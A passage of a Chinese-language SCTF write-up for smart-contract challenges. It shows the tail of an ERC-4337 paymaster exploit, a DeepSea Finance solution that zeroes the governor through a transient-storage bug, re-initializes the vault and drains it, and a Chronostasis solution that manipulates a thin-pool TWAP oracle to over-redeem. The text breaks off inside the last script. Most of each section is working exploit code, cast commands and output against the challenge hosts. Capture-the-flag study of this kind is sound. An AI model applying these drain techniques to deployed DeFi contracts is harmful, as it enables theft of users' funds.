312        "paymasterAndData": bytes.fromhex(paymaster_addr[2:]),
313        "signature": b"",
314    }
315    op0["signature"] = pack_signature(player, user_op_hash(op0))
316
317    admin_execute = admin_account.functions.execute(
318        player.address,
319        admin_balance,
320        b"",
321    )._encode_transaction_data()
322
323    op1 = {
324        "sender": admin_account_addr,
325        "nonce": admin_account.functions.nonce().call(),
326        "initCode": b"",
327        "callData": bytes.fromhex(admin_execute[2:]),
328        "callGasLimit": 200000,
329        "verificationGasLimit": 300000,
330        "preVerificationGas": 50000,
331        "maxFeePerGas": USER_OP_GAS_PRICE,
332        "maxPriorityFeePerGas": USER_OP_GAS_PRICE,
333        "paymasterAndData": b"",
334        "signature": b"",
335    }
336
337    ops = [
338        (
339            op0["sender"],
340            op0["nonce"],
341            op0["initCode"],
342            op0["callData"],
343            op0["callGasLimit"],
344            op0["verificationGasLimit"],
345            op0["preVerificationGas"],
346            op0["maxFeePerGas"],
347            op0["maxPriorityFeePerGas"],
348            op0["paymasterAndData"],
349            op0["signature"],
350        ),
351        (
352            op1["sender"],
353            op1["nonce"],
354            op1["initCode"],
355            op1["callData"],
356            op1["callGasLimit"],
357            op1["verificationGasLimit"],
358            op1["preVerificationGas"],
359            op1["maxFeePerGas"],
360            op1["maxPriorityFeePerGas"],
361            op1["paymasterAndData"],
362            op1["signature"],
363        ),
364    ]
365
366    tx = entry_point.functions.handleOps(ops, player.address).build_transaction(
367        {
368            "from": player.address,
369            "nonce": w3.eth.get_transaction_count(player.address, "pending"),
370            "gas": 1500000,
371            "gasPrice": w3.eth.gas_price,
372            "chainId": w3.eth.chain_id,
373        }
374    )
375    signed = player.sign_transaction(tx)
376    tx_hash = w3.eth.send_raw_transaction(raw_tx(signed))
377    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
378    if receipt.status != 1:
379        raise RuntimeError("handleOps failed")
380    print(f"[+] handleOps: {tx_hash.hex()}")
381
382    solved = setup.functions.isSolved().call()
383    balance = w3.eth.get_balance(admin_account_addr)
384    print(f"[+] solved: {solved}")
385    print(f"[+] admin balance: {balance}")
386    if not solved:
387        raise RuntimeError("challenge is still unsolved")
388
389
390def fetch_flag(sock: socket.socket) -> str:
391    send_line(sock, "3")
392    data = recv_until(sock, b"Choice >")
393    text = data.decode(errors="replace")
394    sys.stdout.write(text)
395    match = re.search(r"(SCTF\{[^}]+\})", text)
396    if not match:
397        raise RuntimeError("flag not found in server output")
398    return match.group(1)
399
400
401def main() -> None:
402    with socket.create_connection((HOST, PORT), timeout=10) as sock:
403        instance = launch_instance(sock)
404        solve_instance(instance)
405        flag = fetch_flag(sock)
406        print(f"[+] flag: {flag}")
407
408
409if __name__ == "__main__":
410    main()
```

输出是：

text

```
1[+] paymaster: 0x663F3ad617193148711d28f5334eE4Ed07016602
2[+] handleOps: e2d8820f973816b867e2f45f0b702470c9d27af5c87a55c49ac7d1d0a9b9c4cd
3[+] solved: True
4[+] admin balance: 0
```

然后服务端返回：

text

```
1Congratulations! Challenge solved!
2FLAG: SCTF{Krypt0n0r_0xccfa0_#3!(D1n0)@bc}
```

最后复盘一下，这题真正危险的点不是“4337 很复杂”，而是它把“只能在 paymaster validation 阶段调用”的能力当成了足够强的权限边界，但没有继续限制“到底是谁在这个阶段调用”。
一旦攻击者自己部署一个 paymaster，这个边界就等于没有。

而且 `preApprovedSenders` 这个白名单又直接绕过了签名校验，所以整条利用链比“恶意 module + delegatecall”还短，甚至不需要控制管理员私钥，也不需要污染 `owner`。

### FLAG

flag

```
🚩SCTF{Krypt0n0r_0xccfa0_#3!(D1n0)@bc}
```

## DeepSea Finance

### Challenge

> DeepSea Finance 是一个多资产借贷和跨链收益协议。nc 1.95.206.213 5000
>
> DeepSea Finance is a multi-asset lending and cross-chain yield protocol.nc 1.95.206.213 5000

### Solution

先看 `README.md`，目标写得很直接：

solidity

```solidity
1function isSolved() external view returns (bool) {
2    return wbtc.balanceOf(address(vaultProxy)) == 0;
3}
```

也就是说只要把 vault 里的 WBTC 清空就行。

然后看 `Setup.sol`。部署流程大概是：

solidity

```solidity
1wbtc   = new MockERC20("Wrapped Bitcoin", "WBTC", 8);
2usdc   = new MockERC20("USD Coin",         "USDC", 6);
3oracle = new PriceOracle(address(this));
4
5oracle.setPrice(address(wbtc), 60_000e18);
6oracle.setPrice(address(usdc), 1e18);
7
8DeepSeaVault impl = new DeepSeaVault(relaySeed);
9
10RoutedProxy proxy = new RoutedProxy(
11    address(impl),
12    address(this),
13    routingDomain,
14    initData
15);
16
17vaultProxy = DeepSeaVault(address(proxy));
18
19vaultProxy.addMarket(address(wbtc), 10, 1e12);
20vaultProxy.addMarket(address(usdc),  5, 1e14);
21
22wbtc.mint(address(proxy), 10e8);
23usdc.mint(address(proxy), 600_000e6);
24
25usdc.mint(player, 10e6);
```

初始 vault 里有 `10e8` WBTC，也就是 10 BTC，玩家只有 `10e6` USDC，也就是 10 USDC。

第一眼先看正常业务逻辑能不能借贷套出来。WBTC 价格是 `60000e18`，USDC 是 `1e18`，LTV 是 75%。玩家最多只能用 10 USDC 抵押借出 7.5 美元价值的资产，距离 10 WBTC 差太远，所以常规 `deposit -> borrow` 这条路基本不用继续。

接着看 flashloan。`flashLoan()` 要求回调结束后余额至少是 `balBefore + fee`：

solidity

```solidity
1uint256 balAfter = IERC20(token).balanceOf(address(this));
2require(balAfter >= balBefore + fee, "Flash loan not repaid");
```

这个也不能直接白嫖。

继续看权限相关函数。`governor` 可以 `addMarket/propose`，guardian 可以 `emergencyWithdraw/recoverERC20`。但是初始 `governor` 是 `Setup`，guardian 是两个硬编码地址，玩家都不是。

然后看跨链 relay。这里有一个看起来很诱人的函数：

solidity

```solidity
1function processTranscript(bytes[] calldata cmds) external {
2    bytes32 ctx = _loadRelayContext();
3    require(ctx != bytes32(0), "No active relay context");
4
5    assembly { tstore(_RELAY_FLAG, 1) }
6
7    uint256 n = cmds.length;
8    for (uint256 i = 0; i < n; i++) {
9        (bool ok, ) = address(this).delegatecall(cmds[i]);
10        require(ok, "Relay operation reverted");
11    }
12
13    assembly { tstore(_RELAY_FLAG, 0) }
14    _advanceRelayNonce();
15    emit RelayExecuted();
16}
17
18function settleAsset(
19    address token,
20    address recipient,
21    uint256 amount
22) external {
23    uint256 flag;
24    assembly { flag := tload(_RELAY_FLAG) }
25    require(flag == 1, "No active relay");
26    token.safeTransfer(recipient, amount);
27    emit AssetSettled(token, recipient, amount);
28}
```

如果能让 relay context 非零，就可以让 `processTranscript()` delegatecall `settleAsset()`，直接把 WBTC 转走。但是 `commitCrossChainState()` 禁止写入真正被 `_loadRelayContext()` 读取的 reserved route：

solidity

```solidity
1require(
2    !(
3        keccak256(sourceChain) == keccak256(bytes(RELAY_SOURCE)) &&
4        keccak256(lane) == keccak256(bytes(RELAY_AUTH_LANE))
5    ),
6    "reserved route"
7);
```

所以我先把这条路放一边，继续找 storage 或 transient storage 相关的问题。

直接看 storage layout：

powershell

```powershell
1forge inspect src/vault/DeepSeaVault.sol:DeepSeaVault storage-layout
```

关键结果是：

text

```
1| Name                   | Slot |
2|------------------------|------|
3| _status                | 0    |
4| governor               | 1    |
5| priceOracle            | 2    |
6| rewardToken            | 3    |
7| _pendingRewardOperator | 4    |
8| markets                | 5    |
9| positions              | 6    |
10| guardians              | 7    |
```

这里记住 `governor` 在 slot 1。

然后搜索一下合约里所有 `tstore/tload/transient` 相关代码。`CrossChainRelay.sol` 里有两个 transient 变量：

solidity

```solidity
1address internal transient _epochAnchor;
2address internal transient _epochOperator;
```

`DeepSeaVault.sol` 的 reward 逻辑会碰到 `_epochOperator`：

solidity

```solidity
1function claimRewards(address token) external nonReentrant {
2    _settlePendingRewards(msg.sender, token);
3    UserPosition storage pos = positions[msg.sender][token];
4    uint256 amt = pos.pendingRewards;
5    if (amt > 0 && IERC20(rewardToken).balanceOf(address(this)) >= amt) {
6        pos.pendingRewards = 0;
7        rewardToken.safeTransfer(msg.sender, amt);
8    }
9    _settleRewardEpoch(token);
10}
11
12function _settleRewardEpoch(address token) internal {
13    bytes32 epochId = keccak256(abi.encodePacked(token, block.chainid));
14    _stageRewardOperator(epochId);
15    _finalizeRewardEpoch(msg.sender);
16}
17
18function _finalizeRewardEpoch(address operator) internal {
19    _epochOperator = operator;
20    delete _epochOperator;
21}
```

这里本来只是 transient storage 的读写，交易结束就会消失，正常看不应该影响持久化 storage。

但是继续看优化后的 IR：

powershell

```powershell
1forge inspect src/vault/DeepSeaVault.sol:DeepSeaVault ir-optimized | Select-String -Pattern "finalizeRewardEpoch|tstore|tload|storage_set_to_zero" -Context 4,8
```

能看到关键片段：

solidity

```solidity
1function fun_finalizeRewardEpoch(var_operator)
2{
3    ...
4    update_transient_storage_value_offset_address_to_address(0x01, expr)
5    ...
6    storage_set_to_zero_address(0x01, 0)
7}
```

这就不对了。`_epochOperator = operator` 确实是 transient 写入 slot `0x01`，但是后面的 `delete _epochOperator` 被编译成了对普通 storage slot `0x01` 清零。

而普通 storage slot 1 正好是：

text

```
1governor
```

所以只要任意调用一次 `claimRewards()`，就会走到 `_finalizeRewardEpoch()`，然后把 `governor` 清成 `address(0)`。

`initialize()` 的保护条件又刚好是：

solidity

```solidity
1function initialize(
2    address          _oracle,
3    address          _rewardToken,
4    address[] calldata _guardians
5) external {
6    require(governor == address(0), "Already initialized");
7    governor    = msg.sender;
8    priceOracle = IVaultOracle(_oracle);
9    rewardToken = _rewardToken;
10    for (uint256 i = 0; i < _guardians.length; i++) {
11        if (!guardians[_guardians[i]]) {
12            guardians[_guardians[i]] = true;
13            guardianCount++;
14        }
15    }
16}
```

这表明利用链可以变得很短：

1. 调用 `claimRewards(wbtc)`，触发错误的 persistent storage 清零，把 `governor` 变成零地址。
2. 重新调用 `initialize(oracle, usdc, [player])`，把玩家设为新 `governor`，并加入 guardian。
3. 调用 `emergencyWithdraw(wbtc, player, 10e8)`，用 guardian 权限转走所有 WBTC。
4. `Setup.isSolved()` 返回 `true`。

拿到平台给的 `RPC/PK/SETUP` 后可以这样验证：

powershell

```powershell
1$env:RPC="http://1.95.206.213:5009"
2$env:PK="0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d"
3$env:SETUP="0x5FbDB2315678afecb367f032d93F642f64180aa3"
4
5$vault = cast call $env:SETUP "vaultProxy()(address)" --rpc-url $env:RPC
6$wbtc  = cast call $env:SETUP "wbtc()(address)" --rpc-url $env:RPC
7$usdc  = cast call $env:SETUP "usdc()(address)" --rpc-url $env:RPC
8$oracle = cast call $env:SETUP "oracle()(address)" --rpc-url $env:RPC
9$player = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8"
10
11cast send $vault "claimRewards(address)" $wbtc --rpc-url $env:RPC --private-key $env:PK
12cast call $vault "governor()(address)" --rpc-url $env:RPC
13
14cast send $vault "initialize(address,address,address[])" $oracle $usdc "[$player]" --rpc-url $env:RPC --private-key $env:PK
15
16cast send $vault "emergencyWithdraw(address,address,uint256)" $wbtc $player 1000000000 --rpc-url $env:RPC --private-key $env:PK
17
18cast call $env:SETUP "isSolved()(bool)" --rpc-url $env:RPC
```

其中 `claimRewards()` 之后读 `governor()`，会得到零地址 `0x0000000000000000000000000000000000000000`

最后 `isSolved()` 返回 `true`

#### 完整解题脚本

python

```python
1import re
2import time
3
4from eth_abi import encode
5from eth_account import Account
6from eth_utils import keccak
7from pwn import remote
8from web3 import Web3
9
10
11HOST = "1.95.206.213"
12PORT = 5000
13TEAM_TOKEN = b"8fea26245973f8380f952cd422b686ad"
14
15
16def selector(signature: str) -> bytes:
17    return keccak(text=signature)[:4]
18
19
20def send_tx(w3: Web3, private_key: str, to: str, data: bytes) -> str:
21    acct = Account.from_key(private_key)
22    tx = {
23        "chainId": w3.eth.chain_id,
24        "from": acct.address,
25        "to": Web3.to_checksum_address(to),
26        "nonce": w3.eth.get_transaction_count(acct.address),
27        "data": data,
28        "gas": 500_000,
29        "maxFeePerGas": w3.to_wei(2, "gwei"),
30        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
31        "value": 0,
32    }
33    signed = Account.sign_transaction(tx, private_key)
34    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
35    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=30)
36    if receipt.status != 1:
37        raise RuntimeError(f"tx failed: {tx_hash.hex()}")
38    return tx_hash.hex()
39
40
41def call_address(w3: Web3, to: str, signature: str) -> str:
42    ret = w3.eth.call({
43        "to": Web3.to_checksum_address(to),
44        "data": selector(signature),
45    })
46    return Web3.to_checksum_address(ret[-20:])
47
48
49def call_bool(w3: Web3, to: str, signature: str) -> bool:
50    ret = w3.eth.call({
51        "to": Web3.to_checksum_address(to),
52        "data": selector(signature),
53    })
54    return int.from_bytes(ret, "big") != 0
55
56
57def call_uint(w3: Web3, to: str, signature: str, arg_types=None, args=None) -> int:
58    arg_types = arg_types or []
59    args = args or []
60    ret = w3.eth.call({
61        "to": Web3.to_checksum_address(to),
62        "data": selector(signature) + encode(arg_types, args),
63    })
64    return int.from_bytes(ret, "big")
65
66
67def main() -> None:
68    io = remote(HOST, PORT)
69
70    io.recvuntil(b"Choice > ")
71    io.sendline(b"1")
72    io.recvuntil(b"Token > ")
73    io.sendline(TEAM_TOKEN)
74
75    banner = io.recvuntil(b"Choice > ", timeout=30).decode("latin-1", errors="replace")
76    print(banner)
77
78    rpc = re.search(r"RPC URL\s*:\s*(\S+)", banner).group(1)
79    setup = Web3.to_checksum_address(
80        re.search(r"Setup contract\s*:\s*(0x[0-9a-fA-F]{40})", banner).group(1)
81    )
82    player = Web3.to_checksum_address(
83        re.search(r"Player address\s*:\s*(0x[0-9a-fA-F]{40})", banner).group(1)
84    )
85    player_key = re.search(r"Player key\s*:\s*(0x[0-9a-fA-F]{64})", banner).group(1)
86
87    w3 = Web3(Web3.HTTPProvider(rpc))
88    for _ in range(30):
89        if w3.is_connected():
90            break
91        time.sleep(1)
92    if not w3.is_connected():
93        raise RuntimeError("RPC did not become available")
94
95    vault = call_address(w3, setup, "vaultProxy()")
96    wbtc = call_address(w3, setup, "wbtc()")
97    usdc = call_address(w3, setup, "usdc()")
98    oracle = call_address(w3, setup, "oracle()")
99
100    print(f"setup = {setup}")
101    print(f"vault = {vault}")
102    print(f"wbtc  = {wbtc}")
103    print(f"usdc  = {usdc}")
104    print(f"oracle= {oracle}")
105    print(f"player= {player}")
106
107    if not call_bool(w3, setup, "isSolved()"):
108        # 1. 触发 delete transient 变量的编译错误，清空 persistent slot 1，也就是 governor。
109        send_tx(
110            w3,
111            player_key,
112            vault,
113            selector("claimRewards(address)") + encode(["address"], [wbtc]),
114        )
115
116        # 2. governor 已经是 address(0)，重新 initialize，把玩家加入 guardian。
117        send_tx(
118            w3,
119            player_key,
120            vault,
121            selector("initialize(address,address,address[])")
122            + encode(["address", "address", "address[]"], [oracle, usdc, [player]]),
123        )
124
125        # 3. 用 guardian 权限转走 10 WBTC。
126        send_tx(
127            w3,
128            player_key,
129            vault,
130            selector("emergencyWithdraw(address,address,uint256)")
131            + encode(["address", "address", "uint256"], [wbtc, player, 1_000_000_000]),
132        )
133
134    solved = call_bool(w3, setup, "isSolved()")
135    vault_wbtc = call_uint(w3, wbtc, "balanceOf(address)", ["address"], [vault])
136    print(f"solved = {solved}")
137    print(f"vault_wbtc = {vault_wbtc}")
138
139    if not solved:
140        raise RuntimeError("exploit failed")
141
142    io.sendline(b"2")
143    print(io.recvrepeat(10).decode("latin-1", errors="replace"))
144    io.close()
145
146
147if __name__ == "__main__":
148    main()
```

运行结果：

text

```
1solved=True, vault_wbtc=0
2
3[*] Checking on-chain state via isSolved()...
4
5====================================================
6  Congratulations! Challenge solved!
7====================================================
8  FLAG: SCTF{d33p_s34_f1n4nc3_!$_dr41n3d_2026@#^&*}
9====================================================
```

### FLAG

flag

```
🚩SCTF{d33p_s34_f1n4nc3_!$_dr41n3d_2026@#^&*}
```

## Chronostasis

### Challenge

> 指针划过表盘，却在目光落下的那一刻……停住了。
> ——不，那不是静止。
> 在两次观测之间的裂隙里，某些东西正在改变。
> nc 1.95.63.227 7000 以开始。
>
> The hand sweeps across the dial, yet the moment your eyes land upon it…
> …it halts.
> No — it was never still.
> Something shifts in the rift between observations.
> Start via nc 1.95.63.227 7000.

### Solution

附件核心就几个文件：

- `src/Setup.sol`
- `src/vault/AsyncLPVault.sol`
- `src/oracle/TWAPOracle.sol`
- `src/lib/uniswapv2/*.sol`

直接先看 `README.md` 和 `Setup.sol`。`README.md` 的关键信息：

- 有两个池子：`A/B` 和 `B/C`
- `A/B` 很深，`B/C` 很薄
- 金库包装的是 `A/B` 的 LP
- 赎回分同步 `withdraw()` 和异步 `requestRedeem()/claimRedeem()`
- 胜利条件不是拿到多少钱，而是：

solidity

```solidity
1function isSolved() external view returns (bool) {
2    return vault.totalAssetsLP() < initialVaultLPBalance;
3}
```

这一步很关键，这里其实只需要把 `vault.totalAssetsLP()` 压到初始值以下就行，不需要全提空。

然后继续看 `Setup.sol`，初始状态：

- `A/B` 池深度：`1_000_000e18 / 1_000_000e18`
- `B/C` 池深度：`1_000e18 / 1_000e6`
- 玩家初始资产：`10_000 TKA / 10_000 TKB / 100_000 TKC`
- Setup 还会往 vault 里先存一笔 `A/B` LP，当作可被抽走的 TVL

基于这个分布，第一眼就该盯住薄池 `B/C`。因为 `A/B` 深度太大，玩家手上的 1 万级别资产基本不可能直接操翻它；但 `B/C` 只有 `1000 TKB / 1000 TKC`，玩家手里的 `10000 TKB` 足够把这个池子砸穿。

接着看 `AsyncLPVault.sol`。这里前半段 `deposit()` 和同步 `withdraw()` 都比较正常，真正有问题的是异步赎回。

先看 `requestRedeem()`：

solidity

```solidity
1uint256 snapshot = pricePerShare();
2_transfer(shareOwner, address(this), shares);
3_requests[requestId] = RedeemRequest({
4    owner: shareOwner,
5    receiver: receiver,
6    shares: shares,
7    requestedAt: block.timestamp,
8    snapshotPricePerShare: snapshot,
9    fulfilled: false,
10    canceled: false
11});
```

这里会在申请时把 `pricePerShare()` 锁进 `snapshotPricePerShare`。

再看 `claimRedeem()`：

solidity

```solidity
1uint256 currentLPPrice = lpPriceUSD();
2lpOut = req.shares * req.snapshotPricePerShare / currentLPPrice;
3if (lpOut > totalAssetsLP) lpOut = totalAssetsLP;
```

这就是漏洞点了。

申请时锁的是 `snapshotPricePerShare`，结算时除的是“当前”的 `lpPriceUSD()`。如果能让：

- 申请时的 `snapshotPricePerShare` 尽量高
- 结算时的 `currentLPPrice` 尽量低

那么最后算出来的 `lpOut` 就会被放大。

继续往上追 `pricePerShare()` 和 `lpPriceUSD()`：

solidity

```solidity
1function pricePerShare() public view returns (uint256) {
2    uint256 ts = totalSupply();
3    if (ts == 0) return PRICE_PRECISION;
4    return lpPriceUSD() * totalAssetsLP / ts;
5}
```

solidity

```solidity
1uint256 priceA_in_B = ITWAPOracle(oracle).consultDecimal(pairAB, !abZeroForOne, w, 18);
2uint256 priceB_USD = ITWAPOracle(oracle).consultDecimal(_pairBC, bcZeroForOne, w, 18);
3uint256 priceA_USD = priceA_in_B * priceB_USD / PRICE_PRECISION;
```

`A/B` LP 的价格不是看现货，而是走了一个组合报价：

- `A` 先通过 `A/B` TWAP 报成 `B`
- `B` 再通过 `B/C` TWAP 报成 `USD`

也就是说只要能把 `B/C` 的 TWAP 压低，整个 `A/B` LP 的美元价格也会跟着掉。

接着再看 `TWAPOracle.sol`。这里有两个有用的点。

第一，`update(pair)` 不是 onlyOwner，任何人都能调：

solidity

```solidity
1function update(address pair) external override {
2    if (!registered[pair]) revert PairNotRegistered(pair);
3    ...
4}
```

第二，窗口长度固定在 `Setup` 里：

solidity

```solidity
1uint32 public constant ORACLE_WINDOW = 300;
```

而 consult 的逻辑是从 ring buffer 里找 `[now-window, now]` 内最旧的观测点，再和最新观测点做均值。翻译成利用思路就是：

1. 先让 oracle 记一份“正常价格”的观测
2. 在 `requestRedeem()` 时锁定正常价格快照
3. 然后把 `B/C` 现价砸烂
4. 再等 300 秒，更新 oracle
5. 这时 `claimRedeem()` 用的就是更低的 `currentLPPrice`

到这里思路已经比较明确了，先做本地验证。

#### 本地验证

写一个最小 Forge 测试，专门验证“异步赎回快照价和结算价错配”这件事。

把下面这段内容保存成 `test/Chronostasis.t.sol`，然后直接跑。

solidity

```solidity
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4import {Setup} from "../src/Setup.sol";
5import {TokenA} from "../src/tokens/TokenA.sol";
6import {TokenB} from "../src/tokens/TokenB.sol";
7import {TokenC} from "../src/tokens/TokenC.sol";
8import {TWAPOracle} from "../src/oracle/TWAPOracle.sol";
9import {AsyncLPVault} from "../src/vault/AsyncLPVault.sol";
10import {UniswapV2Router} from "../src/lib/uniswapv2/UniswapV2Router.sol";
11import {IUniswapV2Pair} from "../src/interfaces/IUniswapV2Pair.sol";
12
13interface Vm {
14    function warp(uint256) external;
15    function startPrank(address) external;
16    function stopPrank() external;
17}
18
19contract ChronostasisTest {
20    Vm private constant vm =
21        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
22
23    function testSolveWithAsyncRedeemPriceMismatch() external {
24        address player = address(0xBEEF);
25        Setup setup = new Setup(player);
26
27        TokenA tokenA = setup.tokenA();
28        TokenB tokenB = setup.tokenB();
29        TokenC tokenC = setup.tokenC();
30        UniswapV2Router router = setup.router();
31        TWAPOracle oracle = setup.oracle();
32        AsyncLPVault vault = setup.vault();
33        address pairAB = setup.pairAB();
34        address pairBC = setup.pairBC();
35
36        vm.startPrank(player);
37
38        tokenA.approve(address(router), type(uint256).max);
39        tokenB.approve(address(router), type(uint256).max);
40        tokenC.approve(address(router), type(uint256).max);
41        IUniswapV2Pair(pairAB).approve(address(vault), type(uint256).max);
42
43        router.addLiquidity(
44            address(tokenA),
45            address(tokenB),
46            1_000e18,
47            1_000e18,
48            0,
49            0,
50            player,
51            type(uint256).max
52        );
53
54        uint256 lpBalance = IUniswapV2Pair(pairAB).balanceOf(player);
55        vault.deposit(lpBalance, player);
56
57        vm.warp(block.timestamp + 301);
58        oracle.update(pairAB);
59        oracle.update(pairBC);
60
61        uint256 shares = vault.balanceOf(player);
62        uint256 requestId = vault.requestRedeem(shares, player, player);
63
64        address[] memory path = new address[](2);
65        path[0] = address(tokenB);
66        path[1] = address(tokenC);
67        router.swapExactTokensForTokens(
68            tokenB.balanceOf(player),
69            0,
70            path,
71            player,
72            type(uint256).max
73        );
74
75        vm.warp(block.timestamp + 301);
76        oracle.update(pairAB);
77        oracle.update(pairBC);
78
79        vault.claimRedeem(requestId);
80
81        vm.stopPrank();
82
83        require(setup.isSolved(), "challenge not solved");
84        require(
85            vault.totalAssetsLP() < setup.initialVaultLPBalance(),
86            "vault assets not below initial threshold"
87        );
88    }
89}
```

运行：

bash

```bash
1forge test -vvv --match-test testSolveWithAsyncRedeemPriceMismatch
```

实际 trace 里能看到，结算完以后虽然 vault 还剩不少 LP，但已经满足题目条件了：

- `vault_before = 1099999999999999999999000`
- `vault_after = 1001264449209594574376899`

这时 `isSolved()` 已经是 `true`。也就是说这题不要求最大化收益，只要求靠超额赎回把 vault 资产打到初始值以下。

#### 为什么砸 `B/C` 就够了

这里再把关键链条捋一下。

`claimRedeem()` 算的是：

text

```
1lpOut = shares * snapshotPricePerShare / currentLPPrice
```

而在这个题里：

- `snapshotPricePerShare` 申请时锁定
- `currentLPPrice` 结算时再算
- `currentLPPrice` 又依赖 `B/C` 的 TWAP

所以只要在两次观察之间把 `B/C` 价格压下去，就等于把分母压下去。

而且 `B/C` 是薄池：

- 池里初始只有 `1000 TKB`
- 玩家手里就有 `10000 TKB`

所以直接把玩家剩余 `TKB` 全卖进 `B/C`，TWAP 会明显变低。

#### 完整解题脚本

python

```python
1from __future__ import annotations
2
3import re
4import sys
5from dataclasses import dataclass
6
7from pwn import remote
8from web3 import Web3
9
10
11HOST = "1.95.63.227"
12PORT = 7000
13TEAM_TOKEN = b"8fea26245973f8380f952cd422b686ad"
14MAX_UINT256 = 2**256 - 1
15
16SETUP_ABI = [
17    {"inputs": [], "name": "tokenA", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
18    {"inputs": [], "name": "tokenB", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
19    {"inputs": [], "name": "tokenC", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
20    {"inputs": [], "name": "router", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
21    {"inputs": [], "name": "oracle", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
22    {"inputs": [], "name": "vault", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
23    {"inputs": [], "name": "pairAB", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
24    {"inputs": [], "name": "pairBC", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
25    {"inputs": [], "name": "isSolved", "outputs": [{"type": "bool"}], "stateMutability": "view", "type": "function"},
26]
27
28ERC20_ABI = [
29    {
30        "inputs": [{"name": "spender", "type": "address"}, {"name": "amount", "type": "uint256"}],
31        "name": "approve",
32        "outputs": [{"type": "bool"}],
33        "stateMutability": "nonpayable",
34        "type": "function",
35    },
36    {"inputs": [{"name": "account", "type": "address"}], "name": "balanceOf", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
37]
38
39ROUTER_ABI = [
40    {
41        "inputs": [
42            {"name": "tokenA", "type": "address"},
43            {"name": "tokenB", "type": "address"},
44            {"name": "amountADesired", "type": "uint256"},
45            {"name": "amountBDesired", "type": "uint256"},
46            {"name": "amountAMin", "type": "uint256"},
47            {"name": "amountBMin", "type": "uint256"},
48            {"name": "to", "type": "address"},
49            {"name": "deadline", "type": "uint256"},
50        ],
51        "name": "addLiquidity",
52        "outputs": [{"type": "uint256"}, {"type": "uint256"}, {"type": "uint256"}],
53        "stateMutability": "nonpayable",
54        "type": "function",
55    },
56    {
57        "inputs": [
58            {"name": "amountIn", "type": "uint256"},
59            {"name": "amountOutMin", "type": "uint256"},
60            {"name": "path", "type": "address[]"},
61            {"name": "to", "type": "address"},
62            {"name": "deadline", "type": "uint256"},
63        ],
64        "name": "swapExactTokensForTokens",
65        "outputs": [{"type": "uint256[]"}],
66        "stateMutability": "nonpayable",
67        "type": "function",
68    },
69]
70
71PAIR_ABI = [
72    {"inputs": [{"name": "account", "type": "address"}], "name": "balanceOf", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
73    {
74        "inputs": [{"name": "spender", "type": "address"}, {"name": "amount", "type": "uint256"}],
75        "name": "approve",
76        "outputs": [{"type": "bool"}],
77        "stateMutability": "nonpayable",
78        "type": "function",
79    },
80]
81
82ORACLE_ABI = [
83    {"inputs": [{"name": "pair", "type": "address"}], "name": "update", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
84]
85
86VAULT_ABI = [
87    {
88        "inputs": [{"name": "lpAmount", "type": "uint256"}, {"name": "receiver", "type": "address"}],
89        "name": "deposit",
90        "outputs": [{"type": "uint256"}],
91        "stateMutability": "nonpayable",
92        "type": "function",
93    },
94    {"inputs": [{"name": "account", "type": "address"}], "name": "balanceOf", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
95    {"inputs": [], "name": "totalAssetsLP", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
96    {
97        "inputs": [
98            {"name": "shares", "type": "uint256"},
99            {"name": "receiver", "type": "address"},
100            {"name": "shareOwner", "type": "address"},
101        ],
102        "name": "requestRedeem",
103        "outputs": [{"type": "uint256"}],
104        "stateMutability": "nonpayable",
105        "type": "function",
106    },
107    {
108        "inputs": [{"name": "requestId", "type": "uint256"}],
109        "name": "claimRedeem",
110        "outputs": [{"type": "uint256"}],
111        "stateMutability": "nonpayable",
112        "type": "function",
113    },
114]
115
116
117@dataclass
118class RemoteInfo:
119    rpc: str
120    setup: str
121    pk: str
122    player: str
123
124
125@dataclass
126class TxCtx:
127    w3: Web3
128    account: object
129    nonce: int
130    chain_id: int
131
132
133def parse_instance_info(blob: bytes) -> RemoteInfo:
134    text = blob.decode(errors="ignore")
135
136    def grab(name: str) -> str:
137        m = re.search(rf"{name}\s*:\s*(\S+)", text)
138        if not m:
139            raise RuntimeError(f"missing {name} in:\\n{text}")
140        return m.group(1)
141
142    return RemoteInfo(
143        rpc=grab("RPC URL"),
144        setup=grab("Setup contract"),
145        player=grab("Player address"),
146        pk=grab("Player key"),
147    )
148
149
150def rpc(ctx: TxCtx, method: str, params: list[object]) -> object:
151    res = ctx.w3.provider.make_request(method, params)
152    if "error" in res:
153        raise RuntimeError(f"{method} failed: {res['error']}")
154    return res["result"]
155
156
157def send(ctx: TxCtx, fn) -> str:
158    tx = fn.build_transaction(
159        {
160            "from": ctx.account.address,
161            "nonce": ctx.nonce,
162            "chainId": ctx.chain_id,
163            "gasPrice": ctx.w3.eth.gas_price,
164        }
165    )
166    tx["gas"] = int(tx.get("gas", 500_000) * 1.2) + 10_000
167    signed = ctx.account.sign_transaction(tx)
168    tx_hash = ctx.w3.eth.send_raw_transaction(signed.raw_transaction)
169    receipt = ctx.w3.eth.wait_for_transaction_receipt(tx_hash)
170    ctx.nonce += 1
171    if receipt.status != 1:
172        raise RuntimeError(f"reverted tx {tx_hash.hex()}")
173    return tx_hash.hex()
174
175
176def warp(ctx: TxCtx, seconds: int) -> None:
177    rpc(ctx, "evm_increaseTime", [seconds])
178    rpc(ctx, "evm_mine", [])
179
180
181def exploit(info: RemoteInfo) -> bool:
182    w3 = Web3(Web3.HTTPProvider(info.rpc, request_kwargs={"timeout": 60}))
183    account = w3.eth.account.from_key(info.pk)
184    ctx = TxCtx(
185        w3=w3,
186        account=account,
